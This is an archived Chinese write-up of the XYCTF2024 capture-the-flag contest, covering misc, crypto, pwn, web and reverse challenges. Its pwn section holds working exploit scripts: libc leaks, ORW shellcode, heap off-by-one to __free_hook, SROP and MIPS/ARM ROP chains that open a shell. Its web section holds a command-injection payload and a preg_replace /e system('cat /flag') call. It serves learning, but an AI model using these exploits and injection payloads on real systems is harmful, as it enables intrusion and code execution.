---
title: XYCTF2024 Writeup
author: jht3
blog_name: jht3の个人站
blog_url: https://jht3qaq.github.io/
source_url: https://jht3qaq.github.io/2024/04/26/XYCTF2024-Writeup
published_at: '2024-04-26'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
summary: XYCTF2024 Writeup
license: 版权归原作者所有
content_hash: sha256:166b3e8d21380de97c243a39eb2acc703f330322ddac45fae8e2cc447a78c477
---

> **原文标题**：XYCTF2024 Writeup
> **作者 / 博客**：jht3（[jht3の个人站](https://jht3qaq.github.io/)）
> **原文链接**：<https://jht3qaq.github.io/2024/04/26/XYCTF2024-Writeup>
> **发布日期**：2024-04-26 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 1. MISC

### 1.1. Rosk,Paper,Scissors!

一开始是暴力爆破（就 whilt True: random），后来能看出来规律了就直接找规律了（后面都是[0,0,1,1,2,2]循环），算法什么的根本没管(逃)

```python
from pwn import *
from random import randint

#context.log_level = 'debug'

m = [b"Rock",b"Paper",b"Scissors"]

ans = [0,0,1,1,2,2]*100
ans[1]=1
ans[3]=2

while True:
    try:
        sh = remote('heuctf.cn',11055,level="CRITICAL")
        for _ in range(100):
            sh.recvuntil(b' round\n> ')
            if len(ans) > _:
                sh.sendline(m[ans[_]])
                sh.recvline()
                if sh.recvline() != b"You win!\n":
                    raise Exception()
            else:
                r = randint(0,2)
                sh.sendline(m[r])
                sh.recvline()
                if sh.recvline() == b"You win!\n":
                    ans.append(r)
                    print(ans)
                else:
                    raise Exception()
        sh.interactive()
    except Exception:
        sh.close()
```

### 1.2. game

这游戏我看过，一眼看出来了，当时还是看的狗乔伊视频认识的`BV1f64y1T71B`

### 1.3. 我的二维码为啥扫不出来？

看出来是行和列选7列反转颜色，然后带方框的4行/列能还原，然后大致张这样：

![](./images/01.webp)

这时候还剩3行/列没还原，写个脚本爆破一下吧(虽然是爆破 但是也懒得写爆破算法 于是又用的random 反正跑挺快)：

```python
from PIL import Image
import random
from pyzbar.pyzbar import decode

def reverse_color(x):
    return 0 if x == 255 else 255

def reverse_row_colors(pixels, row, width, block_size=10):
    for x_block in range(width // block_size):
        x = x_block * block_size
        y = row * block_size
        for x_small in range(x, x + block_size):
            for y_small in range(y, y + block_size):
                pixel = pixels[x_small, y_small]
                pixels[x_small, y_small] = reverse_color(pixel)

def reverse_col_colors(pixels, col, height, block_size=10):
    for y_block in range(height // block_size):
        x = col * block_size
        y = y_block * block_size
        for x_small in range(x, x + block_size):
            for y_small in range(y, y + block_size):
                pixel = pixels[x_small, y_small]
                pixels[x_small, y_small] = reverse_color(pixel)

original_img = Image.open("new2.bmp")

while True:
    new_img = original_img.copy()

    width, height = new_img.size
    pixels = new_img.load()

    a = lambda i:reverse_col_colors(pixels,i,height)
    b = lambda i:reverse_row_colors(pixels,i,width)
    for _ in range(3):
        [a,b][random.randint(0,1)](8+random.randint(0,7))

    # new_img.show()
    # input()

    d = decode(new_img)
    if len(d):
        print(decode(new_img))
        break
```

### 1.4. zzl的护理小课堂

(这不是web题?)

一开始试出全部答案发现没卵用，后来阅读源码发现有本地判断逻辑：

```javascript
if (xhr.readyState === 4 && xhr.status === 200) {
                   var score = xhr.responseText;
                   if (score == 100) {
                       document.getElementById('scoreDisplay').innerText = "你的分数是: " + score + "/100 杂鱼,怎么才100分啊";
                   } else if (score < 100) {
                       document.getElementById('scoreDisplay').innerText = "你的分数是: " + score + "/100 noooooob!!";
                   } else {
                       var flagXhr = new XMLHttpRequest();
                       flagXhr.open('GET', 'flag.php', true);
                       flagXhr.onreadystatechange = function() {
                           if (flagXhr.readyState === 4 && flagXhr.status === 200) {
                               var flag = flagXhr.responseText;
                               document.getElementById('scoreDisplay').innerText = "Flag: " + flag;
                           }
                       };
                       flagXhr.send(); // 发送请求获取 flag
                   }
               }
           };
           xhr.send(formData); // 发送请求获取分数
```

那这就简单了，直接复制下面这段到控制台执行就行：

```javascript
var flagXhr = new XMLHttpRequest();
flagXhr.open('GET', 'flag.php', true);
flagXhr.onreadystatechange = function() {
    if (flagXhr.readyState === 4 && flagXhr.status === 200) {
        var flag = flagXhr.responseText;
        document.getElementById('scoreDisplay').innerText = "Flag: " + flag;
    }
};
flagXhr.send(); // 发送请求获取 flag
```

用postman模拟，懒，不如控制台

### 1.5. ez_隐写

首先CRC爆破一下，这个随便搬个网上脚本就行，然后就是隐写，搜半天发现有个52pojie的图片隐写工具，拖进去就能看见了：

![](./images/02.webp)

### 1.6. 熊博士

啊不是，你这图片有啥用啊?我到现在也没懂

(你这不算古典密码学?)

观察到CBXGU和XYCTF挺像的 至少不同字符差的距离都一样 然后进一步用"CBXGU"-"XYCTF"减一下就能看出规律

然后发现就是把字母表发转了，这就简单了

```python
>>> alpha = [chr(i) for i in range(ord('A'),ord('Z')+1)]
>>> d = dict(zip(reversed(alpha),alpha))
>>> "".join([d.get(i,i) for i in "CBXGU{ORF_BV_NVR_BLF_CRZL_QQ}"])
'XYCTF{LIU_YE_MEI_YOU_XIAO_JJ}'
```

真是令人印象深刻的flag

### 1.7. ZIP神之套

不知道为啥这题用john+hashcat爆破不出来，换成ARCHPR秒出

![](./images/03.webp)

![](./images/04.webp)

然后一个套一个flag，很明显的明文攻击：

![](./images/05.webp)

![](./images/06.webp)

### 1.8. 出题有点烦

flag.7z爆破密码123456

第五个图片能直接作为zip打开(woc 7z这么nb?)

![](./images/07.webp)

嗯 然后010看到是尾部附加文件，提取出来，再次爆破

![](./images/08.webp)

密码xyctf，得到真的flag

(欸不是 你那么多图片到底干啥用的?)

### 1.9. 真>签到

文件打不开就直接拖进010了，然后就 签到了

![](./images/09.webp)

### 1.10. 签到

关注公众号发消息即可

### 1.11. TCPL

啊?你这不算RE？

![](./images/10.webp)

按照<https://www.francisz.cn/2021/10/03/riscv-arch-env/> 教程布置一个riscv环境，然后运行即可，把里面的1换成0就是flag（谁叫我user mode不能直接运行起来呢QAQ）

![](./images/11.webp)

### 1.12. 网络追踪

![](./images/12.webp)

![](./images/13.webp)

靶机IP倒是好找，回显的就是靶机：192.168.204.133

然后以ip.src == 192.168.204.133作为过滤条件，能看到端口扫描的过程：

![](./images/14.webp)

然后端口就能出来：445、139、135

然后CVE，这个头疼，因为回显的TCP包上面全是SMB包，猜测就是SMB包打的CVE，然后就是根据SMB包的内容一顿去谷歌瞎搜，什么`\pipe\spoolss`了，什么`\PIPE\browser`了都可能是攻击点，总之最后一顿搜SMB相关的CVE，最后试flag试出来是`CVE-2008-4250`

完整的flag：`XYCTF{192.168.204.133_445_139_135_CVE-2008-4250}`

### 1.13. Osint1

因为有人在小红书上问了，小红书作者还回答了地点，所以大致范围就确定了（小红书链接是百度搜图搜出来的）：

![](./images/15.webp)

![](./images/16.webp)

然后江苏省，南通市，黄海，至于什么路，emmm

因为看另外两张图片有好多风车，就卫星地图把带风车的路都塞一遍就完事了，滨海(东西南北)路我印象里好像都填过一遍

flag：xyctf{江苏省|南通市|滨海东路|黄海}

### 1.14. Osint2

列车好找(大概?)

![](./images/17.webp)

就是你这火车，为啥中途还会变名字啊，搞得我纠结了半天是G3292还是G3293：

![](./images/18.webp)

省就简单了，都洛阳龙门了那肯定河南啊

至于去哪玩，又是一顿爆猜，总之最后才出来flag：xyctf{G3293|河南省|老君山}

### 1.15. EZ_Base1024*2

![](./images/19.webp)

### 1.16. Ez_osint

首先能找到网站

![](./images/20.webp)

然后发现这个网站的ID和事件随线性分布，就，找俩时间接近的帖子，在这之间爬一下公开的帖子：

```python
import requests
from time import sleep
for i in reversed(range(478961,494500)):
    data = requests.get(f"https://www.hi2future.com/Mail/showitem/id/{i}",headers={
        "Referer":"https://www.hi2future.com/Mail/showitem/id/478961",
        "User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
    })
    data.encoding = 'utf-8'
    print(i,end="")
    if "这封并不是公开信" in data.text:
        print("不公开")
    else:
        print("公开")
    sleep(0.05)
```

然后找到帖子：<https://www.hi2future.com/Mail/showitem/id/494468>

这评论区也太难崩了

## 2. Crypto

### 2.1. happy_to_solve1

呃 这题有点太原题了吧

首先一眼看出最大的问题是`sympy.nextprime(p ^ ((1 << 512) - 1))`

然后去上网搜，毕竟我不会啥密码学

然后就在[https://forum.butian.net/share/1752找到了](https://forum.butian.net/share/1752%E6%89%BE%E5%88%B0%E4%BA%86)

题目是2022 zer0pts CTF Anti-Fermat

然后就是把1<<1024换成了1<<512，总之用这个wp的脚本就能解

```python
from Crypto.Util.number import *
import gmpy2
import sympy
n =  24852206647750545040640868093921252282805229864862413863025873203291042799096787789288461426555716785288286492530194901130042940279109598071958012303179823645151637759103558737126271435636657767272703908384802528366090871653024192321398785017073393201385586868836278447340624427705360349350604325533927890879
c =  14767985399473111932544176852718061186100743117407141435994374261886396781040934632110608219482140465671269958180849886097491653105939368395716596413352563005027867546585191103214650790884720729601171517615620202183534021987618146862260558624458833387692782722514796407503120297235224234298891794056695442287
e = 65537
p=(gmpy2.iroot(pow(2,1024)-4*n,2)[0]+pow(2,512))//2
p=int(p)
while(1):
    p=sympy.nextprime(p)
    if(n%p==0):
        print(p)
        break
q=n//p
phi=(p-1)*(q-1)
d=gmpy2.invert(e,phi)
m=pow(c,d,n)
flag=long_to_bytes(int(m))
print(flag)
```

```
11186104509771514497905845277525414324848282003961401424656189058347435564219816052776565548550435972724614541793612778837623695399649245354880712765072167
b'XYCTF{3f22f4efe3bbbc71bbcc999a0a622a1a23303cdc}'
```

### 2.2. Sign1n[签到]

难得有我能看得懂的密码学题

就 多加的减回来就行，swap的换回来就行，就是我咋感觉我处理的这么怪：

```python
s = '12345678901234567890123456789012345678901234567890123456789012345678901234567890123456789012345678901234567890123456789012345678901234567890123456789012345678901234567890123456799123455779902334577801134557889112456678911344578890233457790013355689902335667990134457799122355689001335668891124566780112455679902334568900133566889113356679901245567990233457790013356688901235667800124556889023346678011335668891223467789023445679902334677801123557889122346779901245577991223566890113455689911234677891224556899023'
s = [int(i) for i in s]
s = [(s[i]+10000000-i-1)%10 for i in range(len(s))]
s = "".join([str(i) for i in s])
def swap_bits(input_str):
    input_list = list(input_str)
    length = len(input_list)

    for i in range(length // 2):
        temp = input_list[i]
        input_list[i] = input_list[length - 1 - i]
        input_list[length - 1 - i] = temp

    return ''.join(input_list)
print("0"+swap_bits(s))
```

```powershell
PS C:\Users\jht3\Downloads\Sign1n> python .\exp.py
011001100110110001100001011001110111101100110101011000010110001100110100011001100110010000111000011000110010110101100010011000100110001000110000001011010011010001100100011000010011010100101101001110000110010001100110001110010010110100111001001101010011000100110110011001010011010001100011001101000011100100110111011001000110010101111101000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000
```

![](./images/21.webp)

### 2.3. Sign1n_Revenge

内容同Sign1n[签到]，同一个脚本再跑一遍就完事了

## 3. PWN

终于到我PWN的主场了吗(但是我怎么RE做的最多啊喂)

### 3.1. hello_world(签到)

leak libc然后one gadget

```python
from pwn import *
import os

os.chdir('./bin')
#sh = process("./vuln")
sh = remote('127.0.0.1',11027)

sh.recvuntil(b'please input your name: ')
sh.send(b'a'*(0x20+8))
sh.recvuntil(b'Welcome to XYCTF! ')
sh.recvuntil(b'a'*(0x20+8))
data = sh.recvline()[:-1]
data = data.ljust(8,b'\x00')[:8]
data = u64(data)

libc_base = data-0x29D90
print('libc_base',hex(libc_base))
one_gadget = libc_base+0xebc81
bss_addr = libc_base+0x21bbb0
ret_addr = libc_base+0x29139
print('one_gadget',hex(one_gadget))
print('bss_addr',hex(bss_addr))
sh.recvuntil(b'please input your name: ')
sh.send(b'a'*0x20+p64(bss_addr)+p64(ret_addr)+p64(one_gadget))

sh.interactive()
```

### 3.2. invisible_flag

通过shellcode进行orw，对函数有限制因此使用了openat pread64和sendto

```python
from pwn import *
import os

context.os = 'linux'
context.arch = 'amd64'

os.chdir('./bin')
#sh = process('./vuln')
sh = remote('127.0.0.1',11036)

'''
openat(-100,'flag',0,0)
pread64(3,0x114514500,64,0)
sendto(1,0x114514500,64,0,0,0)
'''

#sendto无法在本地打通 只能打远程

shellcode = '''
mov rax,257
mov rdi,-100
push 0x67616c66
mov rsi,rsp
xor rdx,rdx
xor r10,r10
syscall

mov rax,17
mov rdi,3
mov rsi,0x114514500
mov rdx,64
xor r10,r10
syscall

mov rax,44
mov rdi,1
mov rsi,0x114514500
mov rdx,64
xor r10,r10
xor r9,r9
xor r8,r8
syscall

'''

shellcode = asm(shellcode)
sh.send(shellcode)

sh.interactive()
```

### 3.3. fmt

通过exit_hooko来onegadget

```python
from pwn import *
import os

os.chdir('./bin')
#sh = process('./vuln')
sh = remote('127.0.0.1',11030)
elf = ELF('./vuln')
libc = ELF('./libc-2.31.so')
ld = ELF('ld-2.31.so')

sh.recvuntil(b'Welcome to xyctf, this is a gift: ')

libc_base = sh.recvline()[:-1]
libc_base = eval(libc_base)
libc_base = libc_base - libc.symbols["printf"]
print('libc_base',hex(libc_base))
one_gadget = libc_base + 0xe3b2e
print('one_gadget',hex(one_gadget))
ld_base = libc_base+0x1f4000
print('ld_base',hex(ld_base))
_rtld_global = ld_base+ld.symbols["_rtld_global"]
_dl_rtld_lock_recursive = _rtld_global + 0xf08
print('_dl_rtld_lock_recursive',hex(_dl_rtld_lock_recursive))

input()
sh.send(b'%7$lld'.ljust(8,b'\x00')+p64(_dl_rtld_lock_recursive))
input()
sh.sendline(str(one_gadget).encode())

sh.interactive()
```

### 3.4. static_link

静态链接，直接ORW

```python
from pwn import *
import os

os.chdir('./bin')
#sh = process('./vuln')
sh = remote('127.0.0.1',11038)
elf = ELF('./vuln')

open64_addr = elf.symbols['open64']
read_addr = elf.symbols['read']
puts_addr = elf.symbols['puts']

rdi_ret = 0x0000000000401f1f
rsi_ret = 0x0000000000409f8e
rdx_ret = 0x0000000000451322

flag_addr = 0x4C7500

payload =  b'a'*0x20+p64(0)
payload += p64(rdi_ret)+p64(0)
payload += p64(rsi_ret)+p64(flag_addr)
payload += p64(rdx_ret)+p64(4)
payload += p64(read_addr)
payload += p64(rdi_ret)+p64(flag_addr)
payload += p64(rsi_ret)+p64(0)
payload += p64(rdx_ret)+p64(0)
payload += p64(open64_addr)
payload += p64(rdi_ret)+p64(3)
payload += p64(rsi_ret)+p64(flag_addr)
payload += p64(rdx_ret)+p64(64)
payload += p64(read_addr)
payload += p64(rdi_ret)+p64(flag_addr)
payload += p64(puts_addr)
input()
sh.send(payload)
input()
sh.send(b'flag')

sh.interactive()
```

### 3.5. one_byte

我竟然在比赛快结束的时候打鸡血把这题做出来了

之前只做过板题，对堆不熟，这题libc又比较新，就不太想做

总之unsorted bin leak，在leak的时候记得把tcache耗光

然后one_byte让造成chunk extend造成overlapping

然后改tcache的next地址达到任意写修改free_hook为system（tcache的任意写 感觉比fastbin容易多了 fastbin那个任意写我到现在没布局明白）

```python
from pwn import *
from time import sleep

context.log_level = 'debug'

#sh = process('./vuln')
sh = remote('127.0.0.1',42527)
libc = ELF('libc.so.6')

def add_chunk(idx,size):
    sh.recvuntil(b'>>> ')
    sh.sendline(b'1')
    sh.recvuntil(b'[?] please input chunk_idx: ')
    sh.sendline(str(idx).encode())
    sh.recvuntil(b'[?] Enter chunk size: ')
    sh.sendline(str(size).encode())

def delete_chunk(idx):
    sh.recvuntil(b'>>> ')
    sh.sendline(b'2')
    sh.recvuntil(b'[?] please input chunk_idx: ')
    sh.sendline(str(idx).encode())

def view_chunk(idx):
    sh.recvuntil(b'>>> ')
    sh.sendline(b'3')
    sh.recvuntil(b'[?] please input chunk_idx: ')
    sh.sendline(str(idx).encode())
    data=sh.recvuntil(b'Welcome to XYCTF\n')[:-17]
    return data

def edit_chunk(idx,data):
    sh.recvuntil(b'>>> ')
    sh.sendline(b'4')
    sh.recvuntil(b'[?] please input chunk_idx: ')
    sh.sendline(str(idx).encode())
    sleep(0.5)
    sh.send(data)

for i in range(0x7):
    add_chunk(i,0x200)
add_chunk(7,0x18)
add_chunk(8,0x18)
add_chunk(9,0x200)
add_chunk(10,0x18)
for i in range(0x7):
    delete_chunk(i)
#chunk 9 in unsorted bin
delete_chunk(9)
#chunk 7 off by one change chunk 8 size
edit_chunk(7,b'a'*0x18+b'\x41')
#chunk 8 overlapping with chunk 9
delete_chunk(8)
add_chunk(8,0x38)
#unsorted bin leak
data = view_chunk(8)[0x20:][:8]
libc_base = u64(data)-0x1ecbe0
print('libc_base',hex(libc_base))
system_addr = libc_base + libc.symbols['system']
free_hook = libc_base + libc.symbols['__free_hook']

#旧的chunk全都malloc走
for i in range(0x7):
    add_chunk(i,0x200)
add_chunk(9,0x200)

#再弄点新chunk
add_chunk(0x10,0x18)
add_chunk(0x11,0x18)
add_chunk(0x12,0x28)
add_chunk(0x13,0x18)
add_chunk(0x14,0x28)
#chunk 0x10 off by one
edit_chunk(0x10,b'a'*0x18+b'\x41')
delete_chunk(0x11)
add_chunk(0x11,0x38)
delete_chunk(0x14)
delete_chunk(0x12)
edit_chunk(0x11,p64(0)*3+p64(0x31)+p64(free_hook))
#赎回tcache
add_chunk(0x12,0x28)
add_chunk(0x14,0x28)

#0x14为free_hook
edit_chunk(0x14,p64(system_addr))

add_chunk(0x1f,0x20)
edit_chunk(0x1f,b'/bin/sh\x00')
delete_chunk(0x1f)

sh.interactive()
```

### 3.6. guestbook1

id的最后一位有溢出，能修改rbp变为更小的地址，溢出后两次return会造成栈迁移，能让return落到name段，然后就通过backdoor来getshell

```python
from pwn import *
import os

os.chdir('./bin')
#sh = process('./pwn')
sh = remote('127.0.0.1',11032)
elf = ELF('./pwn')

backdoor = 0x0401323

for i in range(33):
    sh.recvuntil(b'index\n')
    sh.sendline(str(i).encode())
    sh.recvuntil(b'name:\n')
    sh.send(p64(backdoor)*2)
    sh.recvuntil(b'id:\n')
    sh.sendline(b'8')

sh.recvuntil(b'index\n')
sh.sendline(b'-1')

sh.interactive()
```

### 3.7. simple_srop

被限制要ORW了啊，一开始因为找不到大的地址空间写payload卡了半天，后来发现好像随便找个没用过的内存就行

总之先read+栈迁移，然后ORW：

```python
from pwn import *

context.arch = 'amd64'

#sh = process('./vuln')
sh = remote('127.0.0.1',34157)

sigret = 0x401296
fake_stack = 0x404800
syscall_ret = 0x40129D
main_addr = 0x4012A3
flag_addr = fake_stack+0x400

payload = b'a'*0x20+p64(0)
payload += p64(sigret)
sigframe = SigreturnFrame()
sigframe.rax = constants.SYS_read
sigframe.rdi = 0
sigframe.rsi = fake_stack
sigframe.rdx = 0x500
sigframe.rsp = fake_stack
sigframe.rip = syscall_ret
payload += bytes(sigframe)

sh.send(payload)

input()

payload = b''
payload += p64(sigret)
sigframe = SigreturnFrame()
sigframe.rax = constants.SYS_open
sigframe.rdi = flag_addr
sigframe.rsi = 0
sigframe.rdx = 0
sigframe.rsp = fake_stack+0x100
sigframe.rip = syscall_ret
payload += bytes(sigframe)
payload += p64(sigret)
sigframe = SigreturnFrame()
sigframe.rax = constants.SYS_read
sigframe.rdi = 3
sigframe.rsi = flag_addr
sigframe.rdx = 0x100
sigframe.rsp = fake_stack+0x200
sigframe.rip = syscall_ret
payload += bytes(sigframe)
payload += p64(sigret)
sigframe = SigreturnFrame()
sigframe.rax = constants.SYS_write
sigframe.rdi = 1
sigframe.rsi = flag_addr
sigframe.rdx = 0x100
sigframe.rsp = fake_stack+0x300
sigframe.rip = syscall_ret
payload += bytes(sigframe)
payload += p64(main_addr)
payload = payload.ljust(0x400,b'\x00')+b'flag\x00'

sh.send(payload)

sh.interactive()
```

### 3.8. EZ1.0?

啊?为了这个我还特意学了下mips的PWN流程，啊折磨，大致就是写shellcode到栈上，然后通过还原寄存器让fp得jmp_a2的gadget，然后reutrn到sp2a2_jmp_fp的gadget上，此时会让a2=sp+偏移，然后跳到fp上，执行jmp_a2的gadget，就达到了jmp到栈上shellcode的目的

shllcode换了两个，第二个能pwn成功，第一个远程打不通我也不知道为啥，shllcode来源[https://shell-storm.org/shellcode/files/shellcode-80.html：](https://shell-storm.org/shellcode/files/shellcode-80.html%EF%BC%9A)

```python
from pwn import *

context(arch='mips',endian='little',os='linux')

#sh = process(["qemu-mipsel",'-g','1234',"./mips"])
sh = remote('python',11025)
sh.recvuntil(b'welcome XYCTF mips world\n')

sp2a2_jmp_fp = 0x00427968
jmp_a2 = 0x0041FBF4

shellcode =  b'\xff\xff\x10\x04\xab\x0f\x02\x24'
shellcode += b'\x55\xf0\x46\x20\x66\x06\xff\x23'
shellcode += b'\xc2\xf9\xec\x23\x66\x06\xbd\x23'
shellcode += b'\x9a\xf9\xac\xaf\x9e\xf9\xa6\xaf'
shellcode += b'\x9a\xf9\xbd\x23\x21\x20\x80\x01'
shellcode += b'\x21\x28\xa0\x03\xcc\xcd\x44\x03'
shellcode += b'/bin/sh'

shellcode =  b'\x50\x73\x06\x24\xff\xff\xd0\x04\x50\x73\x0f\x24\xff\xff\x06\x28'
shellcode += b'\xe0\xff\xbd\x27\xd7\xff\x0f\x24\x27\x78\xe0\x01\x21\x20\xef\x03'
shellcode += b'\xe8\xff\xa4\xaf\xec\xff\xa0\xaf\xe8\xff\xa5\x23\xab\x0f\x02\x24'
shellcode += b'\x0c\x01\x01\x01/bin/sh'

payload =  b'a'*0x40
payload += p32(jmp_a2)+p32(sp2a2_jmp_fp)
payload += b'a'*0x58 + shellcode

sh.send(payload)
sh.interactive()
```

### 3.9. EZ2.0?

啊?又来?

事后我才发现context的arch还在上一题的mips…不过好像没啥影响

我看网上的wp都是直接return到system，我tm，这也妹有啊

然后找了个syscall的解法，复刻了一下，做出来了

```python
from pwn import *

context(arch='mips',endian='little',os='linux')

#sh = process(["qemu-arm",'-g','1234',"./bin/pwn"])
sh = remote('127.0.0.1',11042)
elf = ELF('./bin/pwn')

svc = 0x0001c58c
movr42r2_blx_r3 = 0x00043224
r7_ret = 0x00027d78
r4_ret = 0x000104e0
r3_ret = 0x00010160
r1_ret = 0x0005f824
r0_ret = 0x0005f73c

str_bin_sh = 0x0008A090

#r0_ret -> r0=str_bin_sh
#r1_ret -> r1=0
#r3_ret -> r3=svc
#r4_ret -> r4=0
#r7_ret -> r7=0xB
#movr42r2_blx_r3 -> r2=r4=0 IP=r3=svc
#svc (R0=str_bin_sh R1=0 R2=0 R7=0xB)  -> get shell

payload =  b'a'*0x44
payload += p32(r0_ret)+p32(str_bin_sh)
payload += p32(r1_ret)+p32(0)
payload += p32(r3_ret)+p32(svc)
payload += p32(r4_ret)+p32(0)
payload += p32(r7_ret)+p32(0xB)
payload += p32(movr42r2_blx_r3)

sh.send(payload)

sh.interactive()
```

## 4. Web

web会不了一点，看我上面的队伍做出的web真的是一大片一大片的，真是馋这个分啊QAQ

### 4.1. 牢牢记住，逝者为大

`cp /flag /var/www/html`解决的问题

这玩意 flag前面没`/`还不行，还有这个目录还在var里，像我这种都把www塞根目录下的，就很，没底

```
http://localhost:46180/?cmd=%0A`$_GET[1]`;%23&1=%24(echo%20-e%20%22\0143\0160\040\057\0146\0154\0141\0147\040\057\0166\0141\0162\057\0167\0167\0167\057\0150\0164\0155\0154\057\0146\0154\0141\0147%22)
```

![](./images/22.webp)

### 4.2. warm up

一顿上网上搜php知识，倒是做出来了

一开始md5弱比较，直接0e比较漏洞：

`http://localhost:47330/?val1=QNKCDZO&val2=s878926199a`

第二层还是弱比较，找个0e开头，md5也是0e开头的字符串：

`http://localhost:47330/?val1=QNKCDZO&val2=s878926199a&md5=0e215962017`

第三层XYCTF_550102591的md5为0e937920457786991080577371025051

结果还是0e啊…直接覆盖XY和XYCTF然后0e比较

`http://localhost:47330/?val1=QNKCDZO&val2=s878926199a&md5=0e215962017&XY=s878926199a&XYCTF=s878926199a`

这咋还有Level2啊，看到preg_match和preg_replace直接上网搜php漏洞

preg_replace能执行，preg_match不能处理数组，php真神奇，但是我a好像直接写正则也没问题，原理我就不懂了，总之最后post了下面这个玩意

`http://127.0.0.1:47330/LLeeevvveeelll222.php?a=/123/e&b=system("cat /flag")&c=123`

![](./images/23.webp)

### 4.3. ezMake

还好我写过make（逃）

直接用make的执行shell功能就能打印出flag

<https://seisman.github.io/how-to-write-makefile/functions.html#shell>

![](./images/24.webp)

### 4.4. ezhttp

首先是看眼F12：

![](./images/25.png)

啊这，然后就找呗

![](./images/26.webp)

![](./images/27.webp)

```
username: XYCTF
password: @JOILha!wuigqi123$
```

![](./images/28.webp)

原神，启动！

![](./images/29.webp)

好好好，XYCTF浏览器

![](./images/30.webp)

好好好 改XFF

![](./images/31.webp)

欸我tm，继续换：

![](./images/32.webp)

试了半天用Client-IP解决了，怎么还有啊.jpg

![](./images/33.webp)

呃啊啊啊啊啊，竟然还有

![](./images/34.webp)

终于结束哩！

### 4.5. ezmd5

上传两个图片并比较，好像要求图片不同md5相同，测试了一下，好像有图片的头几个字节就行了，上网搜有没有md5碰撞器，然后就找到了这个：

![](./images/35.webp)

这下好说了，碰俩图片就行了：

![](./images/36.png)

![](./images/37.webp)

## 5. Reverse

23个题啊 23个题 写题解最累的一回

### 5.1. Trustme

呃，直到我做完了好像才意识到这个有sql注入漏洞

![](./images/38.webp)

类加载的时候有代理，那就看看代理

![](./images/39.webp)

创建了个shell.apk，然后好像调用readDexFileFromApk和splitPayloadFromDex来写入这个apk

![](./images/40.webp)

readDexFileFromApk好像就是从apk中找出classes.dex

![](./images/41.webp)

而splitPayloadFromDex则是从文件尾读了4字节的int作为大小，经查看是4459705，然后调用decrypt xor 0xFF函数写入文件4459705大小的文件，

![](./images/42.webp)

![](./images/43.webp)

是个新apk，拖进jadx看一眼

![](./images/44.webp)

SQL查询数据库啊

![](./images/45.webp)

创建db又是xor 0xFF

打开db看见flag

![](./images/46.webp)

### 5.2. DebugMe

这题好像附加调试器即可，但是android studio即使开了全局调试，也需要apk开启调试功能，结果我还得重新打包apk，android版本太高还有对齐问题安装不上，总之也算坐牢了：

### 5.3. baby unity

Il2CppDumper就行，但是在这之前记得upx unpack一下，能的出来一个26MB的script.json，用Il2CppDumper自带的ida_with_struct_py3.py能把符号加载进IDA中

![](./images/47.webp)

![](./images/48.webp)

可以看到操作就是b64之后xor了一下，随后解出flag

![](./images/49.webp)

### 5.4. ez unity

竟然直接改的文件读取方式，而不是在读取前修复结构，看样子dump不了原文件了

但是frida-il2cpp-bridge能dump C#结构，但是导入不进IDA，看着坐牢

坐牢也看出来加密方法是AES+base64了

其中frida使用看的这个教程<https://blog.csdn.net/weixin_44292683/article/details/132125663>

posershell运行`frida -p 程序PIDr -l D:\ctf\frida-il2cpp-bridge-0.9.0\dist\index.js"`

然后控制台敲代码就能dump C#函数了(就是不能进IDA啊QAQ)：

![](./images/50.webp)

根据dump出来的信息能找到check函数：

```c#
// Assembly-CSharp
class Check : UnityEngine.MonoBehaviour
{

    System.Void Start(); // 0x0027d670
    System.Void Update(); // 0x0027d670
    System.Void OnClick(); // 0x0027d4e0
    System.Boolean CheckFlag(System.String input); // 0x0027d460
    static System.String AESEncrypt(System.String text, System.String key, System.String iv); // 0x0027d200
    static System.String AESDecrypt(System.String text, System.Byte[] key, System.Byte[] iv); // 0x0027d000
    System.Void .ctor(); // 0x0027d680
}
```

![](./images/51.webp)

接着动调找enc的flag

![](./images/52.webp)

enc flag:pNufkEIU9dHjKXYXWiFyrthHYFEfqJAWcPM/t8/zX1w=

这个是base64编码过的在AESEncrypt最后一句话做的b64

接着就aes解密参数

![](./images/53.webp)

key:a216d5d34c2723f5

iv:9f68268f755b1363

![](./images/54.webp)

flag:XYCTF{IL2CPP_1s_intere5t1ng}

### 5.5. 你是真的大学生吗？

16位汇编阅读理解了属于是，当意识到是某种前后xor加密的时候一下子就出了

![](./images/55.webp)

![](./images/56.webp)

flag：xyctf{you_know_8086}

### 5.6. 喵喵喵的flag碎了一地

IDA使用教程了属于是：

![](./images/57.png)

![](./images/58.webp)

![](./images/59.png)

![](./images/60.png)

flag：flag{My_fl@g_h4s_br0ken_4parT_Bu7_Y0u_c@n_f1x_1t!}

### 5.7. 聪明的信使

移位密码了属于是

![](./images/61.webp)

```python
>>> enc = "oujp{H0d_TwXf_Lahyc0_14_e3ah_Rvy0ac@wc!}"
>>> alpha1 = [chr(i) for i in range(ord('A'),ord('Z')+1)]
>>> alpha2 = [chr(i) for i in range(ord('a'),ord('z')+1)]
>>> d1 = dict(zip([chr((ord(i)+9-65)%26+65) for i in alpha1],alpha1))
>>> d2 = dict(zip([chr((ord(i)+9-97)%26+97) for i in alpha2],alpha2))
>>> d1.update(d2)
>>> _ = [d1.get(i,i) for i in enc]
>>> _
['f', 'l', 'a', 'g', '{', 'Y', '0', 'u', '_', 'K', 'n', 'O', 'w', '_', 'C', 'r', 'y', 'p', 't', '0', '_', '1', '4', '_', 'v', '3', 'r', 'y', '_', 'I', 'm', 'p', '0', 'r', 't', '@', 'n', 't', '!', '}']
>>> "".join(_)
'flag{Y0u_KnOw_Crypt0_14_v3ry_Imp0rt@nt!}'
```

### 5.8. 今夕是何年

要不扔到VT上看一眼我都猜不出来是LoongArch架构，这玩意DIE看不出来啊

![](./images/62.webp)

知道架构就好说了

![](./images/63.webp)

### 5.9. ezmath

拆个包先，记得去github下个新的<https://github.com/extremecoders-re/pyinstxtractor/releases>

```powershell
 Desktop  python C:\Users\Munchkin7035\Desktop\pyinstxtractor-2024.04\pyinstxtractor.py C:\Users\Munchkin7035\Desktop\ezmath.exe
[+] Processing C:\Users\Munchkin7035\Desktop\ezmath.exe
[+] Pyinstaller version: 2.1+
[+] Python version: 3.8
[+] Length of package: 4933185 bytes
